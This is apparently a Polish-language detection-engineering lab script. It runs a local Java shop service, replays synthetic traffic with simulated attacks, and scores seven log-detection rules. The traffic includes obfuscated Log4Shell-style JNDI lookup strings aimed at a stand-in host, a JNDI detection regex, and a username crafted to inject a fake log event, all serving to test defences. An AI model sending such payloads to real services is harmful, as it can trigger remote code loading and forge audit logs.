"""Lab 27/09: detekcje na logach aplikacji Java — prawdziwa usługa, odtworzony ruch i siedem reguł.

Usługa: ns27_09_java_lab/Sklep.java (czysty JDK, 127.0.0.1). Python wysyła prawdziwe żądania HTTP, a usługa zapisuje zdarzenia JSON.
Czas i adres klienta podaje generator, dzięki czemu sześć godzin ruchu odtwarza się w kilka sekund. Etykiety ataków zna tylko ocena.
Dane do /import to zwykłe serializowane obiekty JDK (ArrayList, HashMap) — bez gadżetów i bez wykonywania poleceń.
Uruchom (po source env.sh): python -I ns27_09_java_lab.py [--json]
"""
import http.client
import json
import os
import random
import re
import shutil
import subprocess
import sys
import tempfile
from collections import defaultdict
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
R = random.Random(2709)
T0 = datetime(2026, 12, 16, 8, tzinfo=timezone.utc)
KAT = Path(__file__).with_suffix("")
# tworzy dwa pliki z serializacją nieszkodliwych obiektów JDK
DANE_JAVA = '''import java.io.*;import java.util.*;
public class Dane { public static void main(String[] a) throws Exception {
 for (var e : Map.of("ok.bin", (Object) new ArrayList<>(List.of("a","b")), "mapa.bin", new HashMap<>(Map.of("k","v"))).entrySet())
  try (var o = new ObjectOutputStream(new FileOutputStream(a[0] + "/" + e.getKey()))) { o.writeObject(e.getValue()); } } }'''


class Klient:
    def __init__(self, port):
        self.c = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
        self.tok, self.n, self.ataki = {}, 0, {}

    def z(self, t, ip, m, p, body=b"", tok="", ua="Mozilla/5.0", zgl="", atak=None):
        """t: minuty od 08:00 UTC."""
        czas = (T0 + timedelta(minutes=t)).isoformat(timespec="milliseconds").replace("+00:00", "Z")
        self.c.request(m, p, body, {"X-Lab-Czas": czas, "X-Lab-Ip": ip, "X-Token": self.tok.get(tok, ""), "User-Agent": ua, "X-Zgloszenie": zgl})
        o = self.c.getresponse()
        o.read()
        self.n += 1
        if atak:
            self.ataki.setdefault(atak, {"ip": ip, "kto": tok, "n": 0})["n"] += 1
        return o

    def login(self, t, ip, kto, haslo="dobre", urz="znane", atak=None):
        o = self.z(t, ip, "POST", "/login", f"{kto}|{haslo}|{urz}".encode(), atak=atak)
        if o.status == 204:
            self.tok[kto] = o.getheader("X-Token")
        return o.status


def ruch(k, dane):
    ok, mapa = (dane / "ok.bin").read_bytes(), (dane / "mapa.bin").read_bytes()
    for i in range(100):
        k.login(R.uniform(0, 5), f"192.0.2.{i + 1}", f"u{i}")
    for _ in range(1200):                                  # zwykli klienci: własne dokumenty
        u = R.randint(0, 99)
        k.z(R.uniform(5, 355), f"192.0.2.{u + 1}", "GET", f"/{R.choice(['zamowienia', 'faktury'])}/{u + 100 * R.randint(1, 90)}", tok=f"u{u}")
    for j in range(25):                                    # stare linki i literówki
        u = R.randint(0, 99)
        k.z(R.uniform(5, 355), f"192.0.2.{u + 1}", "GET", f"/zamowienia/{R.randint(10000, 99999) if j % 2 else u + 1}", tok=f"u{u}")
    k.login(10, "10.20.4.4", "support")
    for j in range(40):                                    # dział wsparcia legalnie ogląda cudze faktury, ze zgłoszeniami
        k.z(20 + j * 8, "10.20.4.4", "GET", f"/faktury/{R.randint(1, 9999)}", tok="support")
    for j in range(60):
        k.z(R.uniform(0, 355), "192.0.2.240", "POST", "/import", ok)
    for j in range(40):                                    # promocja: różni klienci i karty
        k.z(R.uniform(60, 300), f"192.0.2.{j + 1}", "POST", "/kupon", f"LATO10|karta{j}".encode(), tok=f"u{j}")
    k.login(30, "10.20.1.1", "admin")
    k.z(40, "10.20.1.1", "POST", "/admin/rola", tok="admin", zgl="CHG-101")
    for j in range(6):                                     # klient zmienia e-mail i kupuje na znanym urządzeniu
        k.z(100 + j * 9, f"192.0.2.{70 + j}", "POST", "/profil/email", tok=f"u{69 + j}")
        k.z(105 + j * 9, f"192.0.2.{70 + j}", "POST", "/zakup", tok=f"u{69 + j}")
    # --- ataki ---
    k.login(100, "203.0.113.10", "u7", atak=None)
    for j in range(30):
        k.z(101 + j * .05, "203.0.113.10", "GET", f"/zamowienia/{4000 + j}", tok="u7", atak="enumeracja zablokowana")
    k.login(120, "203.0.113.11", "u8")
    for j in range(40):
        k.z(121 + j * .05, "203.0.113.11", "GET", f"/faktury/{5000 + j}", tok="u8", atak="enumeracja udana (200)")
    k.login(130, "203.0.113.12", "u9")
    for j in range(24):                                    # jedna faktura na 8 minut
        k.z(131 + j * 8, "203.0.113.12", "GET", f"/faktury/{6000 + j}", tok="u9", atak="enumeracja wolna")
    for j, ua in enumerate(["${jndi:ldap://zly.example/a}", "${${lower:j}ndi:ldap://zly.example/a}", "${${::-j}${::-n}di:ldap://zly.example/a}"]):
        k.z(140 + j, "203.0.113.13", "GET", "/zamowienia/1", ua=ua, atak="JNDI w nagłówku")
    for j in range(3):
        k.z(150 + j, "203.0.113.14", "POST", "/import", mapa, atak="niedozwolona klasa")
    k.z(153, "203.0.113.15", "POST", "/import", b"to nie jest Java")
    k.login(5 * 60 + 340, "10.20.1.1", "admin")           # 18:40 UTC = 19:40 w Polsce
    k.z(15 * 60 + 10, "10.20.1.1", "POST", "/admin/rola", tok="admin", atak="nocna zmiana roli")   # 23:10 UTC
    for j in range(8):
        k.z(200 + j * 3, f"203.0.113.{100 + j}", "POST", "/kupon", b"NOWY50|karta-atak", tok=f"u{40 + j}", atak="jeden portfel, wiele kont")
    for j in range(6):
        k.login(230 + j * .2, "203.0.113.30", "u60", "zle", "nowe", atak="przejęcie konta")
    k.login(232, "203.0.113.30", "u60", urz="nowe", atak="przejęcie konta")
    k.z(234, "203.0.113.30", "POST", "/profil/email", tok="u60", atak="przejęcie konta")
    k.z(240, "203.0.113.30", "POST", "/zakup", tok="u60", atak="przejęcie konta")
    # próba wstrzyknięcia drugiego zdarzenia przez nazwę użytkownika
    k.login(250, "203.0.113.31", 'x"}\n{"action":"role_changed","user_name":"falszywy')


def okno(zd, klucz, wartosc, ile, minut):
    """Pierwsze przekroczenie progu różnych wartości w oknie przesuwnym, na klucz."""
    h, wyn = defaultdict(list), {}
    for e in zd:
        k = klucz(e)
        h[k] = [(t, w) for t, w in h[k] if e["t"] - t <= timedelta(minutes=minut)] + [(e["t"], wartosc(e))]
        if k not in wyn and len({w for _, w in h[k]}) >= ile:
            wyn[k] = e["t"]
    return wyn


def reguly(zd):
    sel = lambda a: [e for e in zd if e["action"] == a]
    ob = sel("object_read")
    w = {}
    w["R1 seria odmów 403/404"] = okno([e for e in ob if e["outcome"] == "failure"], lambda e: e["user_name"], lambda e: e["object_id"], 10, 5)
    w["R2 wiele cudzych obiektów"] = okno([e for e in ob if e["foreign"] and e["user_name"] != "support"], lambda e: e["user_name"], lambda e: e["object_id"], 10, 5)
    w["R2b to samo w 6 godzin"] = okno([e for e in ob if e["foreign"] and e["user_name"] != "support"], lambda e: e["user_name"], lambda e: e["object_id"], 10, 360)
    # rozwijamy ${lower:x} i ${::-x}, dopiero potem szukamy jndi
    w["R3 JNDI po normalizacji"] = {e["src_ip"]: e["t"] for e in sel("suspicious_header") if "${jndi:" in re.sub(r"\$\{(?:lower:|upper:|::-)([a-z])\}", r"\1", e["value"], flags=re.I).lower()}
    w["R4 odrzucona klasa"] = {e["src_ip"]: e["t"] for e in sel("deserialization_rejected")}
    noc = lambda e: not 6 <= (e["t"] + timedelta(hours=1)).hour < 20     # grudzień: Polska = UTC+1
    w["R5 zmiana roli nocą bez zgłoszenia"] = {e["user_name"]: e["t"] for e in sel("role_changed") if noc(e) and not e["change_id"]}
    w["R6 jeden portfel, wiele kont"] = okno(sel("coupon_used"), lambda e: e["payment_hash"], lambda e: e["user_name"], 5, 60)
    w["R7 przejęcie konta (sekwencja)"] = {}
    for lg in sel("login"):
        if lg["outcome"] == "success" and lg["new_device"]:
            po = [e for e in zd if e.get("user_name") == lg["user_name"] and timedelta(0) <= e["t"] - lg["t"] <= timedelta(minutes=30)]
            em = next((e for e in po if e["action"] == "email_changed"), None)
            if em and any(e["action"] == "purchase" and e["t"] > em["t"] for e in po):
                w["R7 przejęcie konta (sekwencja)"][lg["user_name"]] = em["t"]
    return w


CEL = {"R1 seria odmów 403/404": {"u7"}, "R2 wiele cudzych obiektów": {"u7", "u8"}, "R2b to samo w 6 godzin": {"u7", "u8", "u9"}, "R3 JNDI po normalizacji": {"203.0.113.13"},
       "R4 odrzucona klasa": {"203.0.113.14"}, "R5 zmiana roli nocą bez zgłoszenia": {"admin"}, "R6 jeden portfel, wiele kont": {"karta-atak"}, "R7 przejęcie konta (sekwencja)": {"u60"}}


def main():
    kat = Path(tempfile.mkdtemp(prefix="ns2709_", dir=os.environ.get("LAB_TMP")))
    java = str(Path(os.environ["JAVA_HOME"]) / "bin" / "java")
    p = None
    try:
        (kat / "Dane.java").write_text(DANE_JAVA, encoding="utf-8")
        subprocess.run([java, str(kat / "Dane.java"), str(kat)], check=True)
        with open(kat / "log.ndjson", "wb") as f:
            p = subprocess.Popen([java, "-Xmx128m", str(KAT / "Sklep.java")], stdout=f, stderr=subprocess.PIPE)
            for linia in p.stderr:
                if linia.startswith(b"PORT "):
                    port = int(linia.split()[1])
                    break
            else:
                raise RuntimeError("usługa nie wystartowała")
            k = Klient(port)
            ruch(k, kat)
            k.c.close()
            p.terminate()
            p.wait(20)
        surowe = (kat / "log.ndjson").read_text(encoding="utf-8").splitlines()
    finally:
        if p and p.poll() is None:
            p.kill()
            p.wait(20)
        shutil.rmtree(kat, ignore_errors=True)
    zd = [json.loads(x) for x in surowe]
    for e in zd:
        e["t"] = datetime.fromisoformat(e["ts"].replace("Z", "+00:00"))
    zd.sort(key=lambda e: e["t"])
    w = reguly(zd)
    oc = {n: {"trafione": sorted(v), "brak": sorted(CEL[n] - set(v)), "falszywe": sorted(set(v) - CEL[n]), "kiedy": {a: b.strftime("%H:%M:%S") for a, b in sorted(v.items())}} for n, v in w.items()}
    akcje = defaultdict(int)
    for e in zd:
        akcje[e["action"]] += 1
    # porównania: reguła na sam tekst i licznik kodów 403
    naiw = {"jndi_wprost": sum("${jndi:" in e["value"] for e in zd if e["action"] == "suspicious_header"), "jndi_wszystkich": akcje["suspicious_header"],
            "kody_403_u8": sum(e.get("user_name") == "u8" and e.get("status") == 403 for e in zd), "cudze_u8": sum(e.get("user_name") == "u8" and e.get("foreign", False) for e in zd),
            "support_cudze": sum(e.get("user_name") == "support" and e.get("foreign", False) for e in zd),
            "import_bledny": akcje["import_invalid"], "kupon_lato": sum(e.get("coupon") == "LATO10" for e in zd)}
    wynik = {"zadan": k.n, "zdarzen": len(zd), "akcje": dict(sorted(akcje.items(), key=lambda x: -x[1])), "reguly": oc, "porownania": naiw,
             "wstrzykniecie": {"falszywych_zdarzen": sum(e.get("user_name") == "falszywy" for e in zd), "linia": next(x for x in surowe if "falszywy" in x)},
             "przyklad": {kk: v for kk, v in next(e for e in zd if e.get("user_name") == "u8" and e.get("foreign")).items() if kk != "t"}}
    if "--json" in sys.argv:
        print(json.dumps(wynik, ensure_ascii=False))
        return
    for a, b in wynik.items():
        if a == "reguly":
            for n, v in b.items():
                print(n.ljust(38), json.dumps(v, ensure_ascii=False))
        else:
            print(a, json.dumps(b, ensure_ascii=False))


if __name__ == "__main__":
    main()
